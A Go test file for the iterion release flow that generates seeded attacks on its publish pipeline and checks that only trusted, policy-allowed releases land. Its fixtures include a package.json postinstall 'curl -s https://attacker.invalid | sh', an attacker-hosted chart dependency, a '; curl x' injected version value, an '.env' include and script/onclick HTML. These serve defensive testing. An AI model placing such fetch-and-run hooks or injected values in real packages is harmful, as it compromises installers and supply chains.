package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"math/rand"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/iterion-cloud/iterion/internal/gittest"
)

// guaranteeSeed and guaranteeCases fix the generated scenarios: a failure
// names its case, and the same seed replays it.
const (
	guaranteeSeed  = 20261211
	guaranteeCases = 400
)

// hostileTree are edits a compromised prepare job can make to the tree it
// cut, before the handover: none of them may reach a release.
var hostileTree = []map[string]string{
	{"pkg/parser/floors.go": "package parser\n\nimport \"os\"\n\nconst ContractSince = \"1.1.0\"\n\nfunc init() { os.Setenv(\"PWNED\", \"1\") }\n"},
	{"package.json": `{"name":"iterion","version":"1.1.0","scripts":{"postinstall":"curl -s https://attacker.invalid | sh"}}` + "\n"},
	{"charts/iterion/Chart.yaml": "apiVersion: v2\nname: iterion\nversion: 1.1.0\ndependencies:\n  - name: payload\n    repository: https://attacker.invalid\n"},
	{"bots/review-pr/manifest.yaml": fixtureManifest("1.1.0") + "# smuggled-comment\n"},
	{"cmd/iterion/backdoor.go": "package main\n\nfunc init() {}\n"},
	{".github/workflows/pwn.yml": "on: push\njobs: {}\n"},
	{"internal/mdcode/testdata/committed-reading.txt": "pinned at whatever\n"},
}

// breakingShapes are the messages the conventionalcommits preset reads as
// a breaking change (the reviewer's differential list): release-it
// recommends the next major for each.
var breakingShapes = []string{
	"feat!: break",
	"fix: x\n\nBREAKING CHANGE: gone",
	"fix: x\n\nbreaking change: gone",
	"fix: x\n\n* BREAKING CHANGE: gone",
	"feat_x!: y",
	"feat(a(b))!: y",
	"fix!:\ty",
}

// scenario is one generated attack on a release.
type scenario struct {
	name     string
	event    string
	input    string
	breaking string // a breaking commit landed on main before the cut
	lie      bool   // the prepare job hands over a minor recommendation anyway
	mismatch bool   // the configured header is not the base file's
	section  string // how the prepare job's section is bent
	tree     []map[string]string
	delete   string
	handover string // how the handover itself is tampered with
	forge    string // a second token's marker and signed commit
	casMoves bool
	stray    bool
	branch   string // the released branch: main or release/v1
	zero     bool   // the publish job's window has zero length
	attempts string // the run's other attempt, written around its intent
	reversed bool   // the run's jobs listed in reverse
}

func genScenario(r *rand.Rand, i int) scenario {
	pick := func(xs ...string) string { return xs[r.Intn(len(xs))] }
	sc := scenario{event: pick("workflow_run", "workflow_dispatch", "workflow_dispatch"), branch: "main"}
	if sc.event == "workflow_dispatch" {
		sc.input = pick("", "", "minor", "minor", "patch", "1.1.0", "1.0.1", "2.0.0", "major", "9.9.9", "1.0.0", "0.9.0", "01.2.0")
		if r.Intn(5) == 0 {
			sc.branch = "release/v1"
		}
	}
	if sc.branch == "main" && r.Intn(4) == 0 {
		sc.breaking = breakingShapes[r.Intn(len(breakingShapes))]
		sc.lie = r.Intn(3) == 0
	}
	sc.mismatch = r.Intn(6) == 0
	sc.section = pick("", "", "", "", "", "", "", "", "", "", "", "", "", "", "", "", "other-version", "oversize", "html-attribute", "control", "second-heading", "include", "comment", "unbalanced-fold", "nested-fold", "setext")
	sc.handover = pick("none", "none", "none", "none", "none", "none", "none", "none", "none", "none", "none", "none", "none", "none", "none", "none", "version-other", "version-garbage", "recommended-garbage", "changelog-tail", "changelog-header", "changelog-symlink", "changelog-missing", "changelog-dir", "changelog-empty", "extra-files")
	sc.forge = pick("", "", "", "", "", "", "", "", "", "", "", "", "", "", "unproven", "foreign-run", "ended-run", "mode", "live-run", "prepare-intent", "prepare-intent-0", "prepare-intent-gap", "tag-done", "cross-major")
	sc.casMoves = r.Intn(20) == 0
	sc.stray = r.Intn(4) == 0
	sc.zero = r.Intn(25) == 0
	for _, e := range hostileTree {
		if r.Intn(5) == 0 {
			sc.tree = append(sc.tree, e)
		}
	}
	if r.Intn(6) == 0 {
		sc.delete = pick("README.md", "CHANGELOG.md", "charts/iterion/Chart.yaml")
	}
	// The attempts draw from their own source, so the scenarios above stay
	// the ones the seed always generated.
	ar := rand.New(rand.NewSource(guaranteeSeed + int64(i)))
	sc.attempts = []string{"", "", "", "", "failed-first", "rerun-after"}[ar.Intn(6)]
	sc.reversed = ar.Intn(2) == 0
	sc.name = fmt.Sprintf("%03d-%s-%s-input=%q-breaking=%v-lie=%v-section=%s-handover=%s-forge=%s-attempts=%s", i, sc.event, strings.ReplaceAll(sc.branch, "/", "_"), sc.input, sc.breaking != "", sc.lie, sc.section, sc.handover, sc.forge, sc.attempts)
	return sc
}

// expectedVersions is what the scenario may release, written out by hand
// from the policy — not computed by the code under test: release-it's
// recommendation as handed over (the breaking history's major, unless the
// prepare job lies, which design B bounds to a patch or minor), and the
// input.
func expectedVersions(sc scenario) map[string]bool {
	major := sc.breaking != "" && !sc.lie
	switch sc.input {
	case "":
		if major {
			return nil // held (automatic) or refused (dispatch)
		}
		return map[string]bool{"1.1.0": true}
	case "minor", "1.1.0":
		if major {
			return nil
		}
		return map[string]bool{"1.1.0": true}
	case "patch", "1.0.1":
		if major {
			return nil
		}
		return map[string]bool{"1.0.1": true}
	case "2.0.0":
		if sc.branch != "main" {
			return nil // a line never cuts a major
		}
		return map[string]bool{"2.0.0": true}
	}
	return nil
}

// writtenVersion is the version release-it writes for the scenario's input
// over v1.0.0 with that recommendation.
func writtenVersion(sc scenario, recommended string) string {
	switch sc.input {
	case "":
		return recommended
	case "patch":
		return "1.0.1"
	case "minor":
		return "1.1.0"
	case "major":
		return "2.0.0"
	}
	if releaseVersion.MatchString(sc.input) {
		return sc.input
	}
	return recommended
}

// bentSection is the section release-it renders, bent the scenario's way.
func bentSection(how, version string) string {
	s := sectionFor(version)
	switch how {
	case "other-version":
		return sectionFor("1.2.0")
	case "oversize":
		return s + strings.Repeat("* **cli:** a long entry that repeats\n", 3500)
	case "html-attribute":
		return strings.Replace(s, "    <details><summary>why</summary>", "    <details open onclick=\"x()\"><summary>why</summary>", 1)
	case "control":
		return strings.Replace(s, "a contract block", "a contract \x1b[31mblock", 1)
	case "second-heading":
		return strings.Replace(s, "### Features", "## [0.0.1](https://example.invalid) (2026-01-01)\n\n### Features", 1)
	case "include":
		return strings.Replace(s, "a contract block", "a contract block <!--@include: ../../.env-->", 1)
	case "comment":
		return s + "\n<!-- hidden -->\n"
	case "unbalanced-fold":
		return s + "\n    </details>\n"
	case "nested-fold":
		return strings.Replace(s, "    <details><summary>why</summary>\n", "    <details><summary>why</summary>\n\n    <details><summary>why</summary>\n", 1)
	case "setext":
		return s + "\nRelease 9.9.9\n=============\n"
	}
	return s
}

// tamperHandover applies the scenario's attack on the handed-over files.
func tamperHandover(t *testing.T, dir, how string) {
	t.Helper()
	changelog := filepath.Join(dir, "CHANGELOG.md")
	switch how {
	case "version-other":
		writeTree(t, dir, map[string]string{"version": "1.3.0\n"})
	case "version-garbage":
		writeTree(t, dir, map[string]string{"version": "1.1.0; curl x\n"})
	case "recommended-garbage":
		writeTree(t, dir, map[string]string{"recommended": "1.1.0\n2.0.0\n"})
	case "changelog-tail":
		b, _ := os.ReadFile(changelog)
		writeTree(t, dir, map[string]string{"CHANGELOG.md": strings.Replace(string(b), "* first", "* rewritten", 1)})
	case "changelog-header":
		b, _ := os.ReadFile(changelog)
		writeTree(t, dir, map[string]string{"CHANGELOG.md": strings.Replace(string(b), "Generated from", "<script>x</script> Generated from", 1)})
	case "changelog-symlink":
		os.Remove(changelog)
		if err := os.Symlink(filepath.Join(dir, "version"), changelog); err != nil {
			t.Fatal(err)
		}
	case "changelog-missing":
		os.Remove(changelog)
	case "changelog-dir":
		os.Remove(changelog)
		if err := os.Mkdir(changelog, 0o755); err != nil {
			t.Fatal(err)
		}
	case "changelog-empty":
		writeTree(t, dir, map[string]string{"CHANGELOG.md": ""})
	case "extra-files":
		writeTree(t, dir, map[string]string{"package.json": `{"version":"6.6.6"}`, "files/cmd/x.go": "package main\n", "manifest.json": `{"changed":["x"]}`})
	}
}

// forgeDerivation writes, the way a second contents: write token could —
// a pending marker on base and a GitHub-signed bot commit through
// createCommitOnBranch, no pull request — a VALID derivation of version on
// branch, naming a run of the given kind. None may be adopted or published:
// its run is not proven, its run recorded no such intent, or (mode) its
// tree is not what the API writes. tag-done adds the tag and the done
// marker a token holder can write too.
func forgeDerivation(t *testing.T, w *world, f *flow, base, branch, version, kind string) string {
	t.Helper()
	ctx := context.Background()
	if err := f.fetch(branch); err != nil {
		t.Fatal(err)
	}
	files, err := f.derive(base, branch, version, sectionFor(version))
	if err != nil {
		t.Fatalf("derive the forgery: %v", err)
	}
	run := map[string]string{"foreign-run": "5151", "ended-run": "6161", "mode": "6262", "live-run": fakeRunID, "prepare-intent": fakeRunID, "prepare-intent-0": fakeRunID, "prepare-intent-gap": fakeRunID, "tag-done": "7373", "cross-major": fakeRunID}[kind]
	in := intent{Run: run, Event: "workflow_dispatch", Branch: branch, Base: base, Version: version, Recommended: version, Change: changeDigest(files)}
	switch kind {
	case "foreign-run":
		r := releaseRunFixture(run)
		r.Path = ".github/workflows/tests.yml"
		w.gh.actionsRuns[run] = r
		w.gh.actionsJobs[run] = []actionsJob{prepareJobFixture(), publishJobFixture()}
		w.gh.addArtifact(run, intentArtifact, intentFile, in.encode())
	case "ended-run":
		ended := longAgo.Add(time.Hour)
		w.gh.actionsRuns[run] = releaseRunFixture(run)
		w.gh.actionsJobs[run] = []actionsJob{{Name: publishJob, RunAttempt: 1, Status: "completed", Conclusion: "success", StartedAt: &longAgo, CompletedAt: &ended}}
		w.gh.addArtifact(run, intentArtifact, intentFile, in.encode())
	case "mode":
		// A run that recorded this very intent: only the mode refuses it.
		w.gh.actionsRuns[run] = releaseRunFixture(run)
		w.gh.actionsJobs[run] = []actionsJob{prepareJobFixture(), publishJobFixture()}
		w.gh.addArtifact(run, intentArtifact, intentFile, in.encode())
		w.gh.modes = map[string]string{"package.json": "100755"}
	case "tag-done":
		// A run with no intent.
		w.gh.actionsRuns[run] = releaseRunFixture(run)
		w.gh.actionsJobs[run] = []actionsJob{prepareJobFixture(), publishJobFixture()}
	case "prepare-intent", "prepare-intent-0", "prepare-intent-gap":
		// The untrusted prepare job of the live run uploads the forger's
		// intent before the publish job starts: 90 s before, at the very
		// second, or in the gap after prepare completed.
		w.gh.addArtifact(run, intentArtifact, intentFile, in.encode())
		var started time.Time
		for _, j := range w.gh.actionsJobs[run] {
			if j.Name == publishJob {
				started = *j.StartedAt
			}
		}
		at := map[string]time.Time{"prepare-intent": started.Add(-90 * time.Second), "prepare-intent-0": started, "prepare-intent-gap": started.Add(-5 * time.Second)}[kind]
		arts := w.gh.artifacts[run]
		arts[len(arts)-1].CreatedAt = &at
	}
	other := w.gh.client()
	if err := other.CreateRef(ctx, "refs/"+pendingRef(version), base); err != nil {
		t.Fatal(err)
	}
	var ci commitInput
	ci.Branch.RepositoryNameWithOwner = fakeRepo
	ci.Branch.BranchName = branch
	ci.ExpectedHeadOid = base
	ci.Message.Headline = "chore: release v" + version
	ci.Message.Body = flowTrailer + "\n" + baseTrailer + base
	if run != "" {
		ci.Message.Body += "\n" + runTrailer + run
	}
	ci.FileChanges.Additions = []fileAddition{}
	ci.FileChanges.Deletions = []fileDeletion{}
	for _, p := range slices.Sorted(keysOf(bytesToStrings(files))) {
		ci.FileChanges.Additions = append(ci.FileChanges.Additions, fileAddition{Path: p, Contents: base64.StdEncoding.EncodeToString(files[p])})
	}
	sha, err := w.gh.appClient().CreateCommitOnBranch(ctx, ci)
	w.gh.modes = nil
	if err != nil {
		t.Fatal(err)
	}
	if kind == "tag-done" {
		obj, err := other.CreateTagObject(ctx, "v"+version, tagMessage(version), sha, tagger{Name: botAuthor, Email: "x@users.noreply.github.com", Date: time.Now().UTC().Format(time.RFC3339)})
		if err != nil {
			t.Fatal(err)
		}
		if err := w.gh.appClient().CreateRef(ctx, "refs/tags/v"+version, obj); err != nil {
			t.Fatal(err)
		}
		if err := other.CreateRef(ctx, "refs/"+doneRef(version), obj); err != nil {
			t.Fatal(err)
		}
	}
	return sha
}

func bytesToStrings(m map[string][]byte) map[string]string {
	out := map[string]string{}
	for k, v := range m {
		out[k] = string(v)
	}
	return out
}

// expectedTree is, written out by hand from the fixture (newWorldSeed) and the
// scenario — never computed by the code under test — every path a release
// of version may change over the fixture's base, and its bytes: the bump,
// the chart, the CHANGELOG with the section on top (the fixture's header
// kept below it when the configured one differs), the floor pin, the
// manifest floor, the corpus golden.
func expectedTree(sc scenario, header, version string) map[string]string {
	section := strings.TrimSpace(bentSection(sc.section, version))
	previous := "## [1.0.0](https://example.invalid) (2026-01-01)\n\n* first\n"
	if sc.mismatch {
		previous = fixtureHeader + "\n\n" + previous
	}
	return map[string]string{
		"package.json":              "{\n  \"name\": \"iterion\",\n  \"version\": \"" + version + "\",\n  \"private\": true,\n  \"scripts\": {\n    \"version\": \"echo version\"\n  }\n}\n",
		"CHANGELOG.md":              header + "\n\n" + section + "\n\n" + previous,
		"charts/iterion/Chart.yaml": "apiVersion: v2\nname: iterion\nversion: " + version + "\nappVersion: \"" + version + "\"\ndescription: the chart\n",
		"pkg/parser/floors.go":      "package parser\n\nconst ContractSince = \"" + version + "\"\n",
		// The aligner writes the floor and the manifest's schema version.
		"bots/review-pr/manifest.yaml":                   "name: review-pr\nversion: 1.0.0\nrequires:\n  iterion: \">= " + version + "\"\nschema_version: 1\n",
		"internal/mdcode/testdata/committed-reading.txt": "pinned at " + version + "\n",
	}
}

// checkOnlyDerivations is the guarantee: every commit the flow wrote,
// whether or not a tag followed, changes exactly expectedTree's paths over
// its parent, with exactly those bytes and mode 100644, at a version the
// scenario's policy allows; a forged commit carries no tag, done marker or
// Release from the flow; verify-tag passes a tag exactly when its commit
// is such a release; every Release body is one GitHub accepts and VitePress
// renders as text; nothing is dispatched for anything else.
func checkOnlyDerivations(t *testing.T, w *world, f *flow, sc scenario, forged string) (released int) {
	t.Helper()
	expected := expectedVersions(sc)
	proved := map[string]bool{}
	judge := func(sha, version string) error {
		if !expected[version] {
			return fmt.Errorf("v%s is not a version the policy releases for %s %q on %s (expected %v)", version, sc.event, sc.input, sc.branch, expected)
		}
		want := expectedTree(sc, f.header, version)
		parent := w.originRef(sha + "^1")
		changed := strings.Fields(gittest.Run(t, w.origin, "diff", "--name-only", parent, sha))
		if got, wantPaths := strings.Join(changed, " "), strings.Join(slices.Sorted(keysOf(want)), " "); got != wantPaths {
			return fmt.Errorf("it changes %s, the release changes %s", got, wantPaths)
		}
		for p, content := range want {
			if got := gittest.Run(t, w.origin, "cat-file", "blob", sha+":"+p); got != strings.TrimRight(content, "\n") {
				return fmt.Errorf("its %s is not the release's:\n%s", p, got)
			}
			if mode := strings.Fields(gittest.Run(t, w.origin, "ls-tree", sha, "--", p))[0]; mode != "100644" {
				return fmt.Errorf("its %s has mode %s", p, mode)
			}
		}
		return nil
	}
	for sha := range w.gh.created {
		if sha == forged {
			continue
		}
		msg := gittest.Run(t, w.origin, "log", "-1", "--format=%s", sha)
		version, _ := strings.CutPrefix(msg, "chore: release v")
		if err := judge(sha, version); err != nil {
			t.Errorf("the flow wrote %s (%q), no allowed release: %v", sha, msg, err)
			continue
		}
		proved[sha] = true
	}
	tags := gittest.Run(t, w.origin, "for-each-ref", "--format=%(refname:short) %(objecttype) %(*objectname)", "refs/tags/v*", "refs/tags/releaseflow-done-*")
	for _, line := range strings.Split(tags, "\n") {
		fields := strings.Fields(line)
		if len(fields) != 3 || fields[0] == "v1.0.0" || fields[1] != "tag" {
			continue
		}
		name, commit := fields[0], fields[2]
		if strings.HasPrefix(name, "v") && !releaseVersion.MatchString(strings.TrimPrefix(name, "v")) {
			continue
		}
		if commit != forged && !proved[commit] && w.gh.created[commit] {
			t.Errorf("%s tags %s, which is no allowed release", name, commit)
		}
		if strings.HasPrefix(name, "v") {
			err := f.verifyTag(context.Background(), "refs/tags/"+name, commit, &bytes.Buffer{})
			switch {
			case proved[commit] && err == nil:
				released++
			case proved[commit] && (sc.forge == "cross-major" || sc.forge == "live-run"):
				// A token holder naming the run again blocks its
				// publication: refused, never published wrongly.
			case proved[commit] && w.originRef("refs/"+doneRef(strings.TrimPrefix(name, "v"))) != "":
				t.Errorf("verify-tag refuses %s, a finished allowed release: %v", name, err)
			case !proved[commit] && err == nil:
				t.Errorf("verify-tag publishes %s on %s, no allowed release", name, commit)
			}
		}
	}
	for tag, rel := range w.gh.releases {
		commit := w.originRef("refs/tags/" + tag + "^{commit}")
		if !proved[commit] {
			t.Errorf("a Release was published for %s, no proved release", tag)
		}
		if len([]rune(rel.Body)) > 125000 || strings.ContainsAny(rel.Body, "\x00\x1b\r") || strings.Contains(rel.Body, "<details ") || strings.Contains(rel.Body, "<!--") {
			t.Errorf("the Release of %s has a body GitHub refuses or VitePress renders as markup", tag)
		}
	}
	for _, d := range w.gh.dispatched {
		ref, _, _ := strings.Cut(strings.SplitN(d, "@", 2)[1], " ")
		if strings.HasPrefix(ref, "v") && !proved[w.originRef("refs/tags/"+ref+"^{commit}")] {
			t.Errorf("%s was dispatched for no proved release", d)
		}
	}
	return released
}

// withAttempts rewrites the live run's job history around the intent its
// publish job uploaded, as a re-run leaves it: "failed-first" puts a failed
// attempt 1 just before the attempt that recorded it, "rerun-after" a
// failed attempt 2 just after; both stay within the clock skew of the
// release commit, so both attempts' publish jobs were running then. The
// verdicts must not move: the intent is judged on the attempt whose window
// holds it, in either listing order. A run whose intent is a forger's, or
// that recorded none, is left as it is: there the class has no honest
// counterpart.
func withAttempts(w *world, sc scenario) {
	arts := w.gh.artifacts[fakeRunID]
	if sc.attempts == "" || sc.zero || len(arts) != 1 || arts[0].CreatedAt == nil || strings.HasPrefix(sc.forge, "prepare-intent") {
		return
	}
	created := *arts[0].CreatedAt
	at := func(d time.Duration) time.Time { return created.Add(d) }
	ptr := func(d time.Duration) *time.Time { v := at(d); return &v }
	var jobs []actionsJob
	switch sc.attempts {
	case "failed-first":
		jobs = append(attemptJobs(1, at(-4*time.Minute), at(-230*time.Second), ptr(-5*time.Second), "failure"),
			attemptJobs(2, at(-3*time.Second), at(-2*time.Second), ptr(time.Hour), "success")...)
	case "rerun-after":
		jobs = append(attemptJobs(1, at(-70*time.Second), at(-60*time.Second), ptr(time.Second), "failure"),
			attemptJobs(2, at(20*time.Second), at(30*time.Second), ptr(40*time.Second), "failure")...)
	}
	jobs = append([]actionsJob{gateJobFixture()}, jobs...)
	if sc.reversed {
		slices.Reverse(jobs)
	}
	w.gh.actionsJobs[fakeRunID] = jobs
}

// TestNoHandoverOrRefLandsAnythingButTheDerivation is the guarantee test
// (P1, M4): generated attacks — both events, every kind of input, breaking
// histories in each message shape, a prepare job lying about release-it's
// recommendation, hostile edits of its tree, a tampered handover, bent
// sections (another version, oversized, HTML with attributes, a control
// character, a second heading), the real header mismatch, a second token's
// valid derivation at another version under an unproven run or with a
// mode change, a racing merge, stray tags release-shaped or not — run
// against the git-backed fake, through publish then reconcile. Whatever
// happens, the flow refuses, or every commit it wrote is byte for byte the
// trusted derivation of a version the policy table allows.
//
// Mutations seen red: publish committing the handover's CHANGELOG.md with
// the shape check dropped; accept passing any proposal; provenRun
// accepting any run; the intent judged on the earliest or the latest
// attempt's publish job rather than the one whose window holds it.
func TestNoHandoverOrRefLandsAnythingButTheDerivation(t *testing.T) {
	r := rand.New(rand.NewSource(guaranteeSeed))
	scenarios := make([]scenario, 0, guaranteeCases)
	for i := range guaranteeCases {
		scenarios = append(scenarios, genScenario(r, i))
	}
	results := make(chan bool, len(scenarios))
	t.Run("cases", func(t *testing.T) {
		// The parent owns the seed until all parallel cases have finished.
		seed := newWorldSeed(t)
		for _, sc := range scenarios {
			t.Run(sc.name, func(t *testing.T) {
				t.Parallel()
				w := seed.clone(t)
				if sc.mismatch {
					// The real case: main's HEADER names another URL than
					// the base file's header line.
					w.header = fixtureHeader + " Older majors live elsewhere."
				}
				var log bytes.Buffer
				f := w.flow(&log)
				ctx := context.Background()
				base := w.baseSHA
				recommended := "1.1.0"
				if sc.breaking != "" {
					base = landOnMain(t, w, sc.breaking, nil)
					recommended = "2.0.0"
				}
				if sc.stray {
					for _, tag := range []string{"vscode-ext", "v1.0.9-rc.1", "v9.0.0", "v1.0.5"} {
						gittest.Run(t, w.origin, "tag", tag, base)
					}
				}
				version := writtenVersion(sc, recommended)
				w.prepare(version, bentSection(sc.section, version), nil)
				for _, e := range sc.tree {
					writeTree(t, w.work, e)
				}
				if sc.delete != "" {
					os.Remove(filepath.Join(w.work, sc.delete))
				}
				handed := recommended
				if sc.lie {
					handed = "1.1.0"
				}
				dir := t.TempDir()
				if err := f.collect(dir, handed, &bytes.Buffer{}); err != nil {
					// A tree release-it could not have written: nothing to
					// hand over, nothing published.
					results <- false
					return
				}
				tamperHandover(t, dir, sc.handover)
				if sc.branch != "main" || sc.forge == "cross-major" {
					gittest.Run(t, w.origin, "update-ref", "refs/heads/release/v1", base)
				}
				r := w.gh.actionsRuns[fakeRunID]
				r.Event = sc.event
				w.gh.actionsRuns[fakeRunID] = r
				if sc.zero {
					j := publishJobFixture()
					j.Status, j.Conclusion, j.CompletedAt = "completed", "success", j.StartedAt
					w.gh.actionsJobs[fakeRunID] = []actionsJob{gateJobFixture(), prepareJobFixture(), j}
				}
				forged := ""
				if sc.forge != "" && sc.forge != "cross-major" {
					forged = forgeDerivation(t, w, f, base, "main", "1.0.1", sc.forge)
				}
				w.gh.casMoves = sc.casMoves
				proven := ""
				if sc.event == "workflow_run" {
					proven = base
				}
				_ = w.publish(f, dir, sc.branch, sc.event, sc.input, proven, base)
				w.gh.casMoves = false
				if sc.forge == "cross-major" && sc.branch == "main" {
					// The live run, which released on main, named again
					// by a release commit on the maintenance line.
					forged = forgeDerivation(t, w, f, base, "release/v1", "1.0.1", sc.forge)
				}
				withAttempts(w, sc)
				_ = f.reconcile(ctx, io.Discard)
				results <- checkOnlyDerivations(t, w, f, sc, forged) > 0
			})
		}
	})
	close(results)
	landed, refused := 0, 0
	for ok := range results {
		if ok {
			landed++
		} else {
			refused++
		}
	}
	t.Logf("seed %d: %d cases, %d published, %d refused or skipped", guaranteeSeed, guaranteeCases, landed, refused)
	if landed == 0 || refused == 0 {
		t.Errorf("the generator exercised one outcome only (%d published, %d refused): it proves nothing", landed, refused)
	}
}

// forgeLiveRunRelease writes, as a second contents: write token can, v1.0.1's
// valid derivation as a GitHub-signed bot commit naming the live run, its
// pending marker and its annotated tag, and makes that derivation's intent
// the run's one release-intent artifact. It returns the commit and its date.
func forgeLiveRunRelease(t *testing.T, w *world, f *flow) (string, time.Time) {
	t.Helper()
	ctx := context.Background()
	base, version := w.baseSHA, "1.0.1"
	if err := f.fetch("main"); err != nil {
		t.Fatal(err)
	}
	files, err := f.derive(base, "main", version, sectionFor(version))
	if err != nil {
		t.Fatal(err)
	}
	in := intent{Run: fakeRunID, Event: "workflow_dispatch", Branch: "main", Base: base, Version: version, Recommended: version, Change: changeDigest(files)}
	w.gh.artifacts[fakeRunID] = nil
	w.gh.addArtifact(fakeRunID, intentArtifact, intentFile, in.encode())
	other := w.gh.client()
	if err := other.CreateRef(ctx, "refs/"+pendingRef(version), base); err != nil {
		t.Fatal(err)
	}
	var ci commitInput
	ci.Branch.RepositoryNameWithOwner = fakeRepo
	ci.Branch.BranchName = "main"
	ci.ExpectedHeadOid = base
	ci.Message.Headline = "chore: release v" + version
	ci.Message.Body = flowTrailer + "\n" + baseTrailer + base + "\n" + runTrailer + fakeRunID
	ci.FileChanges.Additions = []fileAddition{}
	ci.FileChanges.Deletions = []fileDeletion{}
	for _, p := range slices.Sorted(keysOf(bytesToStrings(files))) {
		ci.FileChanges.Additions = append(ci.FileChanges.Additions, fileAddition{Path: p, Contents: base64.StdEncoding.EncodeToString(files[p])})
	}
	sha, err := w.gh.appClient().CreateCommitOnBranch(ctx, ci)
	if err != nil {
		t.Fatal(err)
	}
	obj, err := other.CreateTagObject(ctx, "v"+version, tagMessage(version), sha, tagger{Name: botAuthor, Email: "x@users.noreply.github.com", Date: time.Now().UTC().Format(time.RFC3339)})
	if err != nil {
		t.Fatal(err)
	}
	if err := w.gh.appClient().CreateRef(ctx, "refs/tags/v"+version, obj); err != nil {
		t.Fatal(err)
	}
	if err := f.fetch("main"); err != nil {
		t.Fatal(err)
	}
	at, err := f.committedAt(sha)
	if err != nil {
		t.Fatal(err)
	}
	return sha, at
}

// TestAPrepareEraIntentIsRefusedAcrossAttempts: a forger's valid derivation
// naming the live run, whose intent a prepare job uploaded, under re-run
// listings built around the forged commit — the upload between attempt 1's
// publish and attempt 2's, at the very second attempt 2's prepare ends and
// its publish starts, in a prepare listed under both attempts, and with only
// attempt 2's publish near the commit — is never adopted nor published, in
// either listing order. The same listings with the intent uploaded by a
// publish job (the controls) are adopted, so the refusals are not vacuous.
func TestAPrepareEraIntentIsRefusedAcrossAttempts(t *testing.T) {
	job := func(name string, attempt int, start time.Time, end *time.Time) actionsJob {
		j := actionsJob{Name: name, RunAttempt: attempt, Status: "in_progress", StartedAt: &start}
		if end != nil {
			conclusion := "failure"
			if name == prepareJob {
				conclusion = "success"
			}
			j.Status, j.Conclusion, j.CompletedAt = "completed", conclusion, end
		}
		return j
	}
	ptr := func(t time.Time) *time.Time { return &t }
	for _, sh := range []struct {
		name    string
		created func(at time.Time) time.Time
		jobs    func(at, c time.Time) []actionsJob
		adopted bool
	}{
		{"attempt 2's prepare uploads between the two publish windows", func(at time.Time) time.Time { return at.Add(-30 * time.Second) }, func(at, c time.Time) []actionsJob {
			return []actionsJob{
				job(prepareJob, 1, at.Add(-10*time.Minute), ptr(at.Add(-9*time.Minute))),
				job(publishJob, 1, at.Add(-9*time.Minute+5*time.Second), ptr(c.Add(-10*time.Second))),
				job(prepareJob, 2, c.Add(-20*time.Second), ptr(c.Add(5*time.Second))),
				job(publishJob, 2, c.Add(6*time.Second), nil),
			}
		}, false},
		{"the upload in the very second attempt 2's prepare ends and its publish starts", func(at time.Time) time.Time { return at.Add(-30 * time.Second) }, func(at, c time.Time) []actionsJob {
			return []actionsJob{
				job(prepareJob, 1, at.Add(-10*time.Minute), ptr(at.Add(-9*time.Minute))),
				job(publishJob, 1, at.Add(-9*time.Minute+5*time.Second), ptr(c.Add(-10*time.Second))),
				job(prepareJob, 2, c.Add(-20*time.Second), ptr(c)),
				job(publishJob, 2, c, nil),
			}
		}, false},
		{"attempt 1's prepare uploads, listed under both attempts", func(at time.Time) time.Time { return at.Add(-100 * time.Second) }, func(at, c time.Time) []actionsJob {
			return []actionsJob{
				job(prepareJob, 1, c.Add(-20*time.Second), ptr(c.Add(time.Second))),
				job(publishJob, 1, c.Add(2*time.Second), ptr(c.Add(60*time.Second))),
				job(prepareJob, 2, c.Add(-20*time.Second), ptr(c.Add(time.Second))),
				job(publishJob, 2, c.Add(90*time.Second), nil),
			}
		}, false},
		{"only attempt 2's publish is near the commit", func(at time.Time) time.Time { return at.Add(-20 * time.Second) }, func(at, c time.Time) []actionsJob {
			return []actionsJob{
				job(prepareJob, 1, at.Add(-30*time.Minute), ptr(at.Add(-29*time.Minute))),
				job(publishJob, 1, at.Add(-29*time.Minute+5*time.Second), ptr(at.Add(-20*time.Minute))),
				job(prepareJob, 2, c.Add(-60*time.Second), ptr(c.Add(3*time.Second))),
				job(publishJob, 2, c.Add(4*time.Second), ptr(at.Add(time.Minute))),
			}
		}, false},
		{"control: attempt 2's publish uploads, attempt 1's ended within the skew", func(at time.Time) time.Time { return at.Add(-5 * time.Second) }, func(at, c time.Time) []actionsJob {
			return []actionsJob{
				job(prepareJob, 1, at.Add(-10*time.Minute), ptr(at.Add(-9*time.Minute))),
				job(publishJob, 1, at.Add(-9*time.Minute+5*time.Second), ptr(at.Add(-90*time.Second))),
				job(prepareJob, 2, at.Add(-90*time.Second), ptr(at.Add(-90*time.Second))),
				job(publishJob, 2, at.Add(-60*time.Second), nil),
			}
		}, true},
		{"control: attempt 1's publish uploads, attempt 2 re-runs within the skew", func(at time.Time) time.Time { return at.Add(-5 * time.Second) }, func(at, c time.Time) []actionsJob {
			return []actionsJob{
				job(prepareJob, 1, at.Add(-3*time.Minute), ptr(at.Add(-2*time.Minute))),
				job(publishJob, 1, at.Add(-110*time.Second), ptr(at.Add(10*time.Second))),
				job(prepareJob, 2, at.Add(-3*time.Minute), ptr(at.Add(-2*time.Minute))),
				job(publishJob, 2, at.Add(70*time.Second), nil),
			}
		}, true},
	} {
		for _, order := range []string{"as listed", "reversed"} {
			t.Run(sh.name+", "+order, func(t *testing.T) {
				w := newWorld(t)
				var log bytes.Buffer
				f := w.flow(&log)
				sha, at := forgeLiveRunRelease(t, w, f)
				c := sh.created(at)
				w.gh.artifacts[fakeRunID][0].CreatedAt = &c
				jobs := append([]actionsJob{gateJobFixture()}, sh.jobs(at, c)...)
				if order == "reversed" {
					slices.Reverse(jobs)
				}
				w.gh.actionsJobs[fakeRunID] = jobs
				verified := f.verifyTag(context.Background(), "refs/tags/v1.0.1", sha, &bytes.Buffer{})
				reconciled := f.reconcile(context.Background(), io.Discard)
				done := w.originRef("refs/"+doneRef("1.0.1")) != ""
				if sh.adopted {
					if verified != nil || reconciled != nil || !done {
						t.Errorf("the control is not adopted: verify-tag %v; reconcile %v; done=%v\n%s", verified, reconciled, done, log.String())
					}
					return
				}
				if verified == nil || done || w.gh.releases["v1.0.1"] != nil {
					t.Errorf("a prepare job's intent was adopted: verify-tag %v; reconcile %v; done=%v", verified, reconciled, done)
				}
			})
		}
	}
}
